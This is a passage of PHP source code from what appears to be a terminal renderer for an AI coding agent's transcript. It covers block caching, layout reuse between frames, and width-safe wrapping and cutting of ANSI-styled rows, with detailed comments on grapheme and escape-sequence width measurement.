                    break;
                }
            }
        }

        $keep = max(0, 2 * $reuse - 1);
        // array_splice() rebuilds the whole list even when it cuts nothing.
        if (\count($layout->pieces) > $keep) {
            array_splice($layout->pieces, $keep);
            array_splice($layout->pieceLines, $keep);
        }
        if (\count($layout->exits) > $reuse) {
            array_splice($layout->exits, $reuse);
        }
        $changed = min($changed, $keep);
        [$state, $parser] = self::layoutExit($layout, $reuse - 1, $initial);
        for ($i = $reuse; $i < $settled; $i++) {
            if ($i > 0) {
                [$layout->pieces[], $state, $parser] = self::fitGap($state, $parser, $initial);
                $layout->pieceLines[] = 1;
            }
            [$text, $rows, $state, $parser, $sensitive] = self::fitBlock($blocks[$i], $width, $frame, $memo, true, $state, $parser, $initial);
            $layout->pieces[] = $text;
            $layout->pieceLines[] = $rows;
            self::noteLayoutExit($layout, $i, $state, $parser, $sensitive);
        }
        $pieces = $layout->pieces;
        $lines = $layout->pieceLines;
        for ($i = $settled, $n = \count($blocks); $i < $n; $i++) {
            if ($i > 0) {
                [$pieces[], $state, $parser] = self::fitGap($state, $parser, $initial);
                $lines[] = 1;
            }
            [$pieces[], $lines[], $state, $parser] = self::fitBlock($blocks[$i], $width, $frame, $memo, false, $state, $parser, $initial);
        }

        return [$pieces, $lines, $changed];
    }

    /**
     * The style state, and the parser holding an unfinished escape if any,
     * that block $block of $layout left for the next one; the initial state
     * before the first block.
     *
     * @return array{0: SgrState, 1: Parser|null}
     */
    private static function layoutExit(TranscriptLayout $layout, int $block, SgrState $initial): array
    {
        if ($block < 0) {
            return [$initial, null];
        }
        $parser = $layout->exitParsers[$block] ?? null;

        // A parser is consumed as it parses: the kept one is a template.
        return [$layout->exits[$block], $parser === null ? null : clone $parser];
    }

    private static function noteLayoutExit(TranscriptLayout $layout, int $block, SgrState $state, ?Parser $parser, bool $sensitive): void
    {
        $layout->exits[$block] = $state;
        if ($parser === null) {
            unset($layout->exitParsers[$block]);
        } else {
            $layout->exitParsers[$block] = clone $parser;
        }
        if ($sensitive) {
            $layout->headSensitive[$block] = true;
        } else {
            unset($layout->headSensitive[$block]);
        }
    }

    /**
     * Whether two lists of tool-row heads hold the same heads, in any order
     * and count: the fitter only asks whether a row contains any of them.
     *
     * @param list<string> $a
     * @param list<string> $b
     */
    private static function sameHeadSet(array $a, array $b): bool
    {
        if ($a === $b) {
            return true;
        }
        $a = array_flip($a);
        $b = array_flip($b);

        return \count($a) === \count($b) && array_diff_key($a, $b) === [];
    }

    /**
     * The blank row between two blocks, which inherits the open state too.
     *
     * @return array{0: string, 1: SgrState, 2: Parser|null}
     */
    private static function fitGap(SgrState $state, ?Parser $parser, SgrState $initial): array
    {
        if ($parser === null && $state == $initial) {
            return ['', $state, null];
        }
        [$gap, $state, $parser] = self::balanceSgr([''], $state, $parser);

        return [$gap[0], $state, $parser];
    }

    /**
     * One block fitted to $width from the style state the block above left:
     * its rows, their count, the state and parser it leaves, and whether a
     * row was over-wide (so its fit reads the frame's tool-row heads). A
     * settled block that starts in the default state goes through
     * {@see FittedBlockMemo}; any other is fitted the slow way.
     *
     * @return array{0: string, 1: int, 2: SgrState, 3: Parser|null, 4: bool}
     */
    private static function fitBlock(string $block, int $width, RenderFrame $frame, FittedBlockMemo $memo, bool $settled, SgrState $state, ?Parser $parser, SgrState $initial): array
    {
        if (!$settled || $parser !== null || $state != $initial) {
            $sensitive = false;
            [$rows, $state, $parser] = self::balanceSgr(
                self::fitRows($block, $width, static function (string $row) use ($frame, &$sensitive): bool {
                    $sensitive = true;

                    return self::isToolCallRow($row, $frame);
                }),
                $state,
                $parser,
            );

            return [implode("\n", $rows), \count($rows), $state, $parser, $sensitive];
        }

        $fitted = $memo->lookup($block, $width);
        if ($fitted !== null) {
            return [$fitted->text, $fitted->lines, $fitted->exit, null, $fitted->headSensitive];
        }
        $overWide = [];
        $rows = self::fitRows($block, $width, static function (string $row) use ($memo, &$overWide): bool {
            $matches = $memo->headMatches($row);
            $overWide[] = [$row, $matches];

            return $memo->live($matches);
        });
        [$rows, $exit, $parser] = self::balanceSgr($rows);
        $fitted = new FittedBlock(implode("\n", $rows), \count($rows), $exit, $overWide !== []);
        // A block that ends inside an unfinished escape hands the next one a
        // Parser holding those bytes: not state an entry can carry, so it is
        // never kept.
        if ($parser === null) {
            $memo->store($block, $width, $fitted, $overWide);
        }

        return [$fitted->text, $fitted->lines, $exit, $parser, $fitted->headSensitive];
    }

    /**
     * The rows of $block, each over-wide one wrapped to $width, or cut when
     * $isToolRow says it is a tool-call row (see {@see fitToPane()}).
     *
     * @param \Closure(string): bool $isToolRow
     * @return list<string>
     */
    private static function fitRows(string $block, int $width, \Closure $isToolRow): array
    {
        $out = [];
        foreach (explode("\n", $block) as $row) {
            if (Width::of($row) <= $width) {
                $out[] = $row;

                continue;
            }
            if ($isToolRow($row)) {
                $out[] = self::hardFit($row, $width);

                continue;
            }
            foreach (self::wrapToPane($row, $width) as $piece) {
                $out[] = $piece;
            }
        }

        return $out;
    }

    /**
     * Paint only the transcript blocks that reach the viewport (on by
     * default), or every block the way every frame did before. The two
     * produce the same frame; the switch exists so a test can compare them.
     *
     * @internal
     */
    public static function setTranscriptWindow(bool $on): void
    {
        self::$transcriptWindow = $on;
    }

    /**
     * While on, every frame {@see renderView()} paints is painted twice, once
     * windowed and once whole, and a difference in the bytes, pictures, click
     * zones, head and zone registries, scroll ceiling or selectable text
     * throws a \LogicException.
     * A guard for tests: it doubles the cost of a frame.
     *
     * @internal
     */
    public static function setTranscriptWindowCheck(bool $on): void
    {
        self::$transcriptWindowCheck = $on;
    }

    /**
     * What the last frame's transcript cost: blocks rendered, blocks served
     * from the block cache, blocks in all, the rows of the fitted body left
     * above the painted window and inside it, the blocks the walk visited
     * (painted or asked again), the blocks taken from the last frame's
     * layout without a visit, the kept blocks fitted again, and the body
     * rows the click-zone searches read. Work counters for tests, which can
     * compare them across session sizes where a time would flake.
     *
     * @internal
     * @return array{rendered: int, served: int, blocks: int, skippedLines: int, windowLines: int, visited: int, reused: int, refitted: int, scannedRows: int}
     */
    public static function transcriptWindowStats(): array
    {
        return self::$windowStats;
    }

    /**
     * Everything a settled block's bytes read that is the same for every
     * block of the frame: theme, width, locale, the settings and modes the
     * row painters consult, the color profile, and whether a live-run
     * registry exists. Built once per frame, compared with each kept
     * record's own. The block's own flags (condensed, open, ...) ride its
     * slot instead.
     */
    private static function blockContext(Theme $theme, int $width, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents): string
    {
        $serials = self::$themeSerials ??= new \WeakMap();
        if (!isset($serials[$theme])) {
            $serials[$theme] = ++self::$nextThemeSerial;
        }

        return implode('|', [
            $serials[$theme],
            $width,
            \SugarCraft\Core\I18n\T::locale(),
            ScreenReaderMode::enabled() ? '1' : '0',
            Chat::mouseClicksEnabled() ? '1' : '0',
            (string) (Style::defaultProfile()->value ?? '-'),
            self::diffStyle(),
            self::diffPreviewRows(),
            self::toolOutputPreviewLines(),
            self::toolOutputExpandedByDefault() ? '1' : '0',
            $agents === null ? '0' : '1',
        ]);
    }

    /**
     * The record $cache keeps for $owner in $slot when it still holds
     * ({@see blockRecordHolds()}), with the frame writes it made replayed;
     * null when the block has to be rendered ({@see keptBlock()}).
     *
     * @param array<string, bool> $expanded
     */
    private static function servedBlock(TranscriptBlockCache $cache, object $owner, string $slot, string $context, bool $toolDefault, RenderFrame $frame, array $expanded, ?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents): ?TranscriptBlockRecord
    {
        $record = $cache->get($owner, $slot);
        if ($record === null || !self::blockRecordHolds($record, $context, $toolDefault, $frame, $expanded, $ledger, $agents)) {
            return null;
        }
        $frame->replay($record->writes);
        self::$windowStats['served']++;

        return $record;
    }

    /**
     * A settled block rendered by $render, its reads and frame writes
     * recorded, and kept for $owner in $slot unless it read something no
     * record can hold: the bytes, and the record kept (null when none was).
     *
     * @param \Closure(): string $render
     * @return array{0: string, 1: TranscriptBlockRecord|null}
     */
    private static function keptBlock(TranscriptBlockCache $cache, object $owner, string $slot, string $context, RenderFrame $frame, \Closure $render): array
    {
        self::$blockDeps = [];
        self::$blockVolatile = false;
        $frame->beginCapture();
        try {
            $bytes = $render();
        } finally {
            $writes = $frame->endCapture();
            $deps = self::$blockDeps;
            self::$blockDeps = null;
        }
        self::$windowStats['rendered']++;
        if (self::$blockVolatile) {
            $cache->forget($owner, $slot);

            return [$bytes, null];
        }
        $record = new TranscriptBlockRecord($context, $deps, $bytes, $writes);
        $cache->put($owner, $slot, $record);

        return [$bytes, $record];
    }

    /**
     * A block rendered on every frame: its bytes read something that moves
     * between frames (a spinner, a live run, a picture's marker id).
     *
     * @param \Closure(): string $render
     */
    private static function volatileBlock(\Closure $render): string
    {
        self::$windowStats['rendered']++;

        return $render();
    }

    /**
     * Whether $record was rendered under this frame's inputs: the same
     * context, and the same answer to every question its render asked.
     * $toolDefault is the `expandToolOutput` setting, which the context
     * already carries.
     *
     * @param array<string, bool> $expanded
     */
    private static function blockRecordHolds(TranscriptBlockRecord $record, string $context, bool $toolDefault, RenderFrame $frame, array $expanded, ?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents): bool
    {
        if ($record->context !== $context) {
            return false;
        }
        foreach ($record->deps as $dep) {
            $holds = match ($dep[0]) {
                'x' => (($expanded[$dep[1]] ?? self::outputExpandedUnder($dep[1], $toolDefault)) === true) === $dep[2],
                'f' => self::isFocusedToolRow($dep[1], $frame) === $dep[2],
                'o' => ($dep[1] === $frame->ctrlOThoughtKey()) === $dep[2],
                'b' => self::pruneBadge($ledger, $dep[1]) === $dep[2],
                'a' => $agents === null || $agents->forCall($dep[1]) === $dep[2],
                default => false,
            };
            if (!$holds) {
                return false;
            }
        }

        return true;
    }

    /**
     * The parts of {@see renderHistory()}'s walk that read the whole history:
     * the rows painted, the last compaction boundary, and the activity runs
     * with their member index and the run Ctrl+O reaches. A pure function of
     * the history's messages (compared by identity, a cheap C loop), the
     * starts of the compressed sections and the `expandToolOutput` setting,
     * so it is kept from the frame before while those stay the same.
     *
     * @param  array<int, Message> $history
     * @param  list<int>           $sectionStarts
     * @return array{visible: array<int, Message>, positions: array<int, int>, lastBoundary: int|null, runOf: array<int, ActivityRun>, ctrlOGroup: string|null}
     */
    private static function historyPlan(array $history, array $sectionStarts, bool $forChat): array
    {
        $expand = self::toolOutputExpandedByDefault();
        $kept = self::$historyPlan;
        if ($kept !== null && $kept['forChat'] === $forChat && $kept['expand'] === $expand
            && $kept['sectionStarts'] === $sectionStarts && $kept['history'] === $history) {
            return $kept['plan'];
        }

        $visible = StepNarration::paintedRows($history);
        $runs = ActivityRuns::forDisplay($visible, $sectionStarts);
        $plan = [
            'visible' => $visible,
            'positions' => array_flip(array_keys($visible)),
            'lastBoundary' => self::lastCompactionBoundary($visible),
            'runOf' => ActivityRuns::byMember($runs),
            'ctrlOGroup' => $forChat ? ActivityRuns::newestResultRun($visible, $runs)?->key : null,
        ];
        self::$historyPlan = ['history' => $history, 'sectionStarts' => $sectionStarts, 'forChat' => $forChat, 'expand' => $expand, 'plan' => $plan];

        return $plan;
    }

    /**
     * How many leading blocks of $layout, last frame's transcript, this frame
     * takes as they are, and which blocks above that point have to be asked
     * again because an input their render read has changed.
     *
     * A frame-wide input that differs (the context string, the compaction
     * boundary, the compressed sections, the registry or the chat) takes
     * nothing. A changed history takes the blocks above the first changed
     * row, and above the activity run around it, whose summary row sits at
     * the run's first member and changes when a member is appended. A live
     * block (a running call or group) is painted again with everything below
     * it. The rest is per block, through the layout's indexes: a changed
     * expansion, row cursor, Ctrl+O target, ledger badge or run under a Task
     * row names the blocks that asked about it, and every picture is painted
     * again for the frame's image layer.
     *
     * @param array<int, Message>   $history the whole history, hidden rows included
     * @param array{visible: array<int, Message>, positions: array<int, int>, lastBoundary: int|null, runOf: array<int, ActivityRun>, ctrlOGroup: string|null} $plan
     * @param array<int, list<\SugarCraft\Code\Context\Pruning\CompressionBlock>> $sections
     * @param array<string, bool>   $expanded
     * @return array{0: int, 1: list<int>}
     */
    private static function layoutReuse(TranscriptLayout $layout, array $history, array $plan, array $sections, string $context, bool $forChat, ?\SugarCraft\Code\Context\Pruning\ContextLedger $ledger, ?\SugarCraft\Code\Agents\Live\AgentLiveRegistry $agents, array $expanded, RenderFrame $frame): array
    {
        $count = $layout->count();
        if (!$layout->valid || $count === 0 || $layout->context !== $context || $layout->forChat !== $forChat
            || $layout->lastBoundary !== $plan['lastBoundary'] || $layout->sections != $sections
            || !array_is_list($history) || !array_is_list($layout->history)) {
            return [0, []];
        }

        $reuse = $count;
        if ($layout->history !== $history) {
            $changed = self::firstDifference($layout->history, $history);
            $from = $changed;
            $before = $changed - 1;
            while ($before >= 0 && !isset($plan['positions'][$before])) {
                $before--;
            }
            if ($before >= 0) {
                foreach ([$layout->runOf[$before] ?? null, $plan['runOf'][$before] ?? null] as $run) {
                    if ($run !== null) {
                        $from = min($from, $run->first());
                    }
                }
            }
            $reuse = self::firstBlockFrom($layout->keys, $from);
        }
        $reuse = min($reuse, $layout->firstLive);
        // A row's blocks are painted together: start at its first one.
        while ($reuse > 0 && $reuse < $count && $layout->keys[$reuse - 1] === $layout->keys[$reuse]) {
            $reuse--;
        }

        $recheck = $layout->pictures;
        if ($layout->ctrlOGroup !== $plan['ctrlOGroup']) {
            foreach ([$layout->ctrlOGroup, $plan['ctrlOGroup']] as $group) {
                if ($group !== null) {
                    $recheck += $layout->groupIndex[$group] ?? [];
                }
            }
        }
        if ($layout->expanded !== $expanded) {
            foreach (self::changedKeys($layout->expanded, $expanded) as $id) {
                $recheck += $layout->expandIndex[$id] ?? [];
                $recheck += $layout->groupIndex[$id] ?? [];
            }
        }
        $focused = $frame->focusedToolRowKeys();
        if ($layout->focused !== $focused) {
            foreach ([...array_diff($layout->focused, $focused), ...array_diff($focused, $layout->focused)] as $key) {
                $recheck += $layout->focusIndex[$key] ?? [];
            }
        }
        $ctrlOKey = $frame->ctrlOThoughtKey();
        if ($layout->ctrlOKey !== $ctrlOKey) {
            foreach ([$layout->ctrlOKey, $ctrlOKey] as $key) {
                if ($key !== null) {
                    $recheck += $layout->ctrlOIndex[$key] ?? [];
                }
            }
        }
        if ($layout->ledger !== $ledger) {
            foreach ($layout->badgeIndex as $i => $badges) {
                foreach ($badges as [$result, $badge]) {
                    if (self::pruneBadge($ledger, $result) !== $badge) {
                        $recheck[$i] = true;

                        break;
                    }
                }
            }
        }
        if ($agents !== null) {
            // Only calls with a run under them now or last frame can answer
            // differently: every other call's row read "no runs" and still
            // does. Another registry (another chat's) can answer anything.
            $calls = $layout->agents === $agents ? $layout->runsRead : $layout->runIndex;
            foreach ($agents->all() as $state) {
                $calls[$state->parentCallId] ??= [];
            }
            foreach ($calls as $call => $_) {
                $call = (string) $call;
                if (isset($layout->runIndex[$call]) && $agents->forCall($call) !== ($layout->runsRead[$call] ?? [])) {
                    $recheck += $layout->runIndex[$call];
                }
            }
        }
        ksort($recheck);

        return [$reuse, array_keys($recheck)];
    }

    /**
     * Where two lists first differ: the length of their longest common
     * prefix, found by halving with whole-slice comparisons (a C loop each)
     * rather than one PHP step per row.
     *
     * @param list<Message> $a
     * @param list<Message> $b
     */
    private static function firstDifference(array $a, array $b): int
    {
        $high = min(\count($a), \count($b));
        if (\array_slice($a, 0, $high) === \array_slice($b, 0, $high)) {
            return $high;
        }
        $low = 0;
        while ($high - $low > 1) {
            $mid = ($low + $high) >> 1;
            if (\array_slice($a, 0, $mid) === \array_slice($b, 0, $mid)) {
                $low = $mid;
            } else {
                $high = $mid;
            }
        }

        return $low;
    }

    /**
     * The first block painted for a visible key at or after $key.
     *
     * @param list<int> $keys each block's visible key, never decreasing
     */
    private static function firstBlockFrom(array $keys, int $key): int
    {
        $low = 0;
        $high = \count($keys);
        while ($low < $high) {
            $mid = ($low + $high) >> 1;
            if ($keys[$mid] < $key) {
                $low = $mid + 1;
            } else {
                $high = $mid;
            }
        }

        return $low;
    }

    /**
     * The keys whose entry differs between two expansion maps.
     *
     * @param array<array-key, bool> $a
     * @param array<array-key, bool> $b
     * @return list<array-key>
     */
    private static function changedKeys(array $a, array $b): array
    {
        $changed = [];
        foreach ($a as $key => $value) {
            if (!\array_key_exists($key, $b) || $b[$key] !== $value) {
                $changed[] = $key;
            }
        }
        foreach ($b as $key => $_) {
            if (!\array_key_exists($key, $a)) {
                $changed[] = $key;
            }
        }

        return $changed;
    }

    /**
     * Set the frame's transcript registries to what they held before block
     * $block of $layout's frame.
     */
    private static function restoreLayoutRegistries(RenderFrame $frame, TranscriptLayout $layout, int $block): void
    {
        [$zones, $lines] = $layout->zoneMarks[$block] ?? [0, 0];
        $frame->restoreTranscriptRegistries(
            \array_slice($layout->heads, 0, $layout->headMarks[$block] ?? 0),
            \array_slice($layout->toolZones, 0, $zones, true),
            \array_slice($layout->agentZones, 0, $lines),
        );
    }

    /**
     * Whether a row painted again as blocks $first..$last of $layout ($metas)
     * left the layout as it was: the same number and kinds of blocks, and the
     * same heads and click zones written to the frame. Its bytes may differ;
     * the caller fits those again in place.
     *
     * @param list<array{0: string, 1: int, 2: TranscriptBlockRecord|null, 3: string|null}> $metas
     */
    private static function recheckHolds(TranscriptLayout $layout, RenderFrame $frame, int $first, int $last, array $metas): bool
    {
        if (\count($metas) !== $last - $first + 1) {
            return false;
        }
        foreach ($metas as $o => $meta) {
            if ($meta[0] !== $layout->kinds[$first + $o]) {
                return false;
            }
        }
        $heads = $layout->headMarks[$first];
        [$zones, $lines] = $layout->zoneMarks[$first];
        [$zonesAfter, $linesAfter] = $layout->zoneMarks[$last + 1];

        return \array_slice($frame->toolRowHeads(), $heads) === \array_slice($layout->heads, $heads, $layout->headMarks[$last + 1] - $heads)
            && \array_slice($frame->toolCallZones(), $zones, null, true) === \array_slice($layout->toolZones, $zones, $zonesAfter - $zones, true)
            && \array_slice($frame->agentLineZones(), $lines) === \array_slice($layout->agentZones, $lines, $linesAfter - $lines);
    }

    /**
     * Keep this frame's transcript as the layout the next frame starts from:
     * the blocks renderHistory() painted ($draft), the frame's registries,
     * and the indexes of what each block's render read. The fitted pieces
     * were written in place by {@see fitLayout()}.
     *
     * @param array<string, mixed> $draft
     * @param list<string>         $blocks the settled blocks
     * @param list<array{0: int, 1: int}> $zoneMarks
     */
    private static function commitLayout(TranscriptLayout $layout, array $draft, array $blocks, RenderFrame $frame, array $zoneMarks, int $bodyRows): void
    {
        $reuse = $draft['reuse'];
        if ($reuse === 0) {
            $layout->expandIndex = [];
            $layout->focusIndex = [];
            $layout->ctrlOIndex = [];
            $layout->badgeIndex = [];
            $layout->runIndex = [];
            $layout->runsRead = [];
            $layout->groupIndex = [];
            $layout->pictures = [];
        }
        $firstLive = $layout->firstLive < $reuse ? $layout->firstLive : null;
        if (\count($layout->keys) > $reuse) {
            array_splice($layout->keys, $reuse);
            array_splice($layout->kinds, $reuse);
        }
        foreach ($draft['metas'] as $i => [$kind, $key, $record, $group]) {
            $layout->keys[$i] = $key;
            $layout->kinds[$i] = $kind;
            unset($layout->pictures[$i], $layout->badgeIndex[$i]);
            if ($kind === 'i') {
                $layout->pictures[$i] = true;
            } elseif ($kind === 'l' && $firstLive === null) {
                $firstLive = $i;
            }
            if ($group !== null) {
                $layout->groupIndex[$group][$i] = true;
            }
            foreach ($record === null ? [] : $record->deps as $dep) {
                match ($dep[0]) {
                    'x' => $layout->expandIndex[$dep[1]][$i] = true,
                    'f' => $layout->focusIndex[$dep[1]][$i] = true,
                    'o' => $layout->ctrlOIndex[$dep[1]][$i] = true,
                    'b' => $layout->badgeIndex[$i][] = [$dep[1], $dep[2]],
                    'a' => self::noteRunsRead($layout, $dep[1], $dep[2], $i),
                    default => null,
                };
            }
        }
        $layout->texts = $blocks;
        $layout->firstLive = $firstLive ?? \count($blocks);
        $layout->zoneMarks = $zoneMarks;
        $layout->zoneMarks[] = [$draft['end'][0], $draft['end'][1]];
        $layout->headMarks = $draft['headMarks'];
        $layout->headMarks[] = $draft['end'][2];
        $layout->heads = $frame->toolRowHeads();
        $layout->toolZones = $frame->toolCallZones();
        $layout->agentZones = $frame->agentLineZones();
        $layout->history = $draft['history'];
        $layout->positions = $draft['plan']['positions'];
        $layout->runOf = $draft['plan']['runOf'];
        $layout->ctrlOGroup = $draft['plan']['ctrlOGroup'];
        $layout->lastBoundary = $draft['plan']['lastBoundary'];
        $layout->sections = $draft['sections'];
        $layout->forChat = $draft['forChat'];
        $layout->context = $draft['context'];
        $layout->ledger = $draft['ledger'];
        $layout->agents = $draft['agents'];
        $layout->expanded = $draft['expanded'];
        $layout->focused = $frame->focusedToolRowKeys();
        $layout->ctrlOKey = $frame->ctrlOThoughtKey();
        $layout->bodyRows = $bodyRows;
        $layout->valid = true;
    }

    /** @param list<object> $runs */
    private static function noteRunsRead(TranscriptLayout $layout, string $call, array $runs, int $block): void
    {
        $layout->runIndex[$call][$block] = true;
        if ($runs === []) {
            unset($layout->runsRead[$call]);
        } else {
            $layout->runsRead[$call] = $runs;
        }
    }

    /**
     * The key of the newest compaction boundary row in $history, or null.
     *
     * @param array<int, Message> $history
     */
    private static function lastCompactionBoundary(array $history): ?int
    {
        $lastBoundary = null;
        foreach ($history as $key => $msg) {
            if (Chat::isCompactionBoundary($msg)) {
                $lastBoundary = $key;
            }
        }

        return $lastBoundary;
    }

    /**
     * Every field of a settled activity run its summary row is painted from
     * ({@see renderActivityGroup()}), as one string.
     */
    private static function activityRunSignature(ActivityRun $run): string
    {
        return $run->key . "\0" . $run->thoughts . "\0" . $run->calls . "\0" . $run->errors
            . "\0" . $run->stopped . "\0" . serialize($run->tools);
    }

    /** Whether any of a row's tool results carries a picture. */
    private static function hasPicture(Message $msg): bool
    {
        foreach ($msg->toolResults as $result) {
            if ($result->hasImage()) {
                return true;
            }
        }

        return false;
    }

    /**
     * Where the painted transcript starts: the first fitted piece to join
     * (always a block, at an even index of $pieceLines, see {@see fitPieces()})
     * and how many rows lie above it. Walks up from the newest piece until
     * $rows rows are collected, and never starts past the last settled
     * block, whose zone counts are the last the frame noted.
     *
     * @param list<int> $pieceLines
     * @return array{0: int, 1: int}
     */
    private static function transcriptWindow(array $pieceLines, int $settledBlocks, int $rows): array
    {
        $collected = 0;
        $first = 0;
        for ($i = \count($pieceLines) - 1; $i >= 0; $i--) {
            $collected += $pieceLines[$i];
            if ($i % 2 === 0 && $collected >= $rows) {
                $first = $i;

                break;
            }
        }
        $first = min($first, 2 * ($settledBlocks - 1));

        return [$first, array_sum(\array_slice($pieceLines, 0, $first))];
    }

    /**
     * Whether a block list joins to the empty body: none, or one empty block.
     *
     * @param list<string> $blocks
     */
    private static function noBlocks(array $blocks): bool
    {
        return $blocks === [] || $blocks === [''];
    }

    /**
     * $blocks with $block after them, or $block alone where the list joins to
     * the empty body: the block form of `$body === '' ? $x : $body . "\n\n" . $x`.
     *
     * @param  list<string> $blocks
     * @return list<string>
     */
    private static function withBlock(array $blocks, string $block): array
    {
        if (self::noBlocks($blocks)) {
            return [$block];
        }
        $blocks[] = $block;

        return $blocks;
    }

    /**
     * Wrap one over-wide row into pieces each of which is at most $width cells
     * AS MEASURED BY {@see Width::of()} — the instrument the invariant is
     * stated in, and the reason this is not a one-line call to
     * {@see Width::wrapAnsi()}.
     *
     * ✅ THE CLUSTER DISAGREEMENT THIS PARAGRAPH DESCRIBED IS FIXED — in
     * sugar-core, in round 40 (2026-08-22), as backlog E68. It is rewritten
     * rather than deleted because the branch below still exists, and a reader
     * who finds a guard with its stated reason removed will delete the guard.
     *
     * WHAT IT SAID. sugar-core measured cell width two ways that disagreed on
     * grapheme clusters: `Width::of()` split with `grapheme_str_split()` where
     * it existed and fell back to ONE CODEPOINT PER CLUSTER where it did not
     * (PHP < 8.4 without that intl function — this repo's baseline is 8.3),
     * while `wrapAnsi()`/`truncateAnsi()` walked their own `nextCluster()`
     * scanner, which DOES join a modifier or a regional-indicator pair. The
     * measured consequence was a factor of two in both directions: 40 flags at
     * cols=40 produced 9 rows up to 74 cells wide, and 80 skin-tone thumbs at
     * cols=100 produced rows of 194, with the wrap reporting success.
     *
     * WHAT IS TRUE NOW. `Width` has ONE segmentation on every PHP version —
     * `graphemes()` walks ICU through `grapheme_extract()`, and `sugar-core`
     * declares `ext-intl` to make that a guarantee rather than a hope. MEASURED
     * on PHP 8.3.6, before -> after the fix: a skin-toned thumb scores
     * `Width::of` 4 -> 2, and a regional-indicator flag was 2 and stays 2. The
     * two accountings agree on clusters.
     *
     * WHY THIS BRANCH STILL EARNS ITS PLACE. A SECOND disagreement survives and
     * it is not about clusters at all: `Width::of()` measures `Ansi::strip()`,
     * which eats a two-byte ECMA-48 Fe escape (ESC-backslash, `ESC P`, `ESC M`)
     * as zero cells, while `truncateAnsi()`'s scanner passes only `ESC [` and
     * `ESC ]` and so reads that second byte as one VISIBLE cell. Round 40
     * measured it at 548-668 over-runs per 400,000 calls, worst +1, and zero
     * over-runs on any input free of an `ESC` + 0x40-0x5f pair. So this stays
     * defended here, in the instrument the caller and the test both use.
     *
     * So: wrap, then MEASURE, and re-ask for a narrower wrap while the answer
     * still does not fit. Re-asking rather than cutting is what keeps the
     * CONTENT: 60 flags at cols=100 are accounted as 60 cells by the wrap and
     * as 120 by the measure, so the first wrap returns the row whole; asking
     * for 83, then 69, then 57, then 50 cells finally splits it into rows of
     * exactly 100 measured cells with all 60 flags still on screen, where a cut
     * at the first disagreement would have deleted 10 of them.
     *
     * Bounded, in two independent ways: the requested width strictly decreases
     * every iteration (the scaled value is always smaller, and `- 1` is the
     * floor if the arithmetic ever says otherwise), and {@see WRAP_RETRY_MAX}
     * caps the attempts regardless. Whatever is still over budget after that is
     * cut by {@see hardFit()} — the bound is never negotiable, only the content
     * preserved on the way to it. Ordinary rows leave after the first wrap.
     *
     * @return list<string>
     */
    private static function wrapToPane(string $row, int $width): array
    {
        $target = $width;
        $pieces = explode("\n", Width::wrapAnsi($row, $target));
        $widest = self::widestOf($pieces);

        for ($attempt = 0; $widest > $width && $target > 1 && $attempt < self::WRAP_RETRY_MAX; $attempt++) {
            $scaled = intdiv($target * $width, $widest);
            $target = max(1, $scaled < $target ? $scaled : $target - 1);
            $pieces = explode("\n", Width::wrapAnsi($row, $target));
            $widest = self::widestOf($pieces);
        }

        $out = [];
        foreach ($pieces as $piece) {
            $out[] = Width::of($piece) <= $width ? $piece : self::hardFit($piece, $width);
        }

        return $out;
    }

    /**
     * Cut $row down until {@see Width::of()} — not `truncateAnsi()`'s own
     * accounting — reads it as fitting $width.
     *
     * The loop exists because those two disagree (see {@see wrapToPane()} for
     * the measurements): asking `truncateAnsi()` for $width cells can hand back
     * 2 × $width of them. Each iteration lowers the request by the measured
     * overshoot and never by less than one cell, so it terminates in a handful
     * of steps and at worst at the empty string — a cut row, never an
     * over-wide one.
     */
    private static function hardFit(string $row, int $width): string
    {
        if ($width <= 0) {
            return '';
        }

        $target = $width;
        $cut = Width::truncateAnsi($row, $target);
        while ($target > 0 && Width::of($cut) > $width) {
            $scaled = intdiv($target * $width, Width::of($cut));
            $target = $scaled < $target ? $scaled : $target - 1;
            $cut = Width::truncateAnsi($row, $target);
        }

        return $cut;
    }

    /**
     * Hold every row of a post-choke-point block to $cols display cells by
     * CUTTING. Named for the work it does, not for its first caller: the
     * Veil overlays and the appended agent strip are BOTH blocks
     * assembled after {@see fitToPane()} had its pass, and the standalone
     * frame has no hosted clipWidth() underneath either.
     *
     * Deliberately not fitToPane(): that WRAPS, and a wrapped box row would
     * add physical rows to a frame renderView() has already sized to $rows —
     * re-opening the very row-collision this guard closes, one row lower. The
     * trade mirrors the hosted path's clipWidth(): a cut row costs a too
     * narrow terminal the overlay's right border; a wrapped row costs every
     * row under the wrap its coordinates.
     *
     * Rows that already fit are returned byte-identical, so a terminal wide
     * enough for the box sees no change at all. No balanceSgr() pass: this
     * guard runs on every overlay frame and would rewrite bytes on rows it did
     * not touch (fitToPane() balances because it wraps); a row hardFit() cuts
     * may end with an open style — the same exposure that row had before this
     * guard existed, and unchanged for every other row.
     *
     * Callers clip BEFORE marking zones: the overlay strings carry no zone
     * sentinels at this point (the palette's item zones are marked on the
     * COMPOSITED frame, after this call), and {@see renderAgentView()} keeps
     * the same order for its `pane:agents` header so hardFit() can never clip
     * a sentinel triple in half here.
     */
    private static function clipRowsToCols(string $block, int $cols): string
    {
        if ($cols <= 0) {
            return $block;
        }

        $rows = explode("\n", $block);
        foreach ($rows as $index => $row) {
            if (Width::of($row) > $cols) {
                $rows[$index] = self::hardFit($row, $cols);
            }
        }

        return implode("\n", $rows);
    }

    /**
     * {@see clipRowsToCols()} for a finished frame that may already carry zone
     * sentinels: a row that has to be cut loses its sentinels first, so the
     * cut cannot land between an open and a close marker. Every zone this
     * renderer marks is single-row, so stripping a whole row removes whole
     * pairs and the other rows' zones still parse. Rows that fit are returned
     * byte-identical, sentinels included.
     */
    private static function clipFrameToCols(string $frame, int $cols): string
    {
        $rows = explode("\n", $frame);
        foreach ($rows as $index => $row) {
            $visible = self::stripZoneMarkers($row);
            if (Width::of($visible) > $cols) {
                $rows[$index] = self::hardFit($visible, $cols);
            }
        }

        return implode("\n", $rows);
    }

    /** @param list<string> $rows */
    private static function widestOf(array $rows): int
    {
        $widest = 0;
        foreach ($rows as $row) {
            $widest = max($widest, Width::of($row));
        }

        return $widest;
    }

    /**
     * Does $row carry the head of a tool row THIS frame emitted?
     *
     * Keyed off the frame's `toolRowHeads` registry, recorded unconditionally,
     * and NOT off the `toolCallZones` click registry. An earlier revision of this method read
     * the click registry and claimed the two "cannot disagree" — they can and
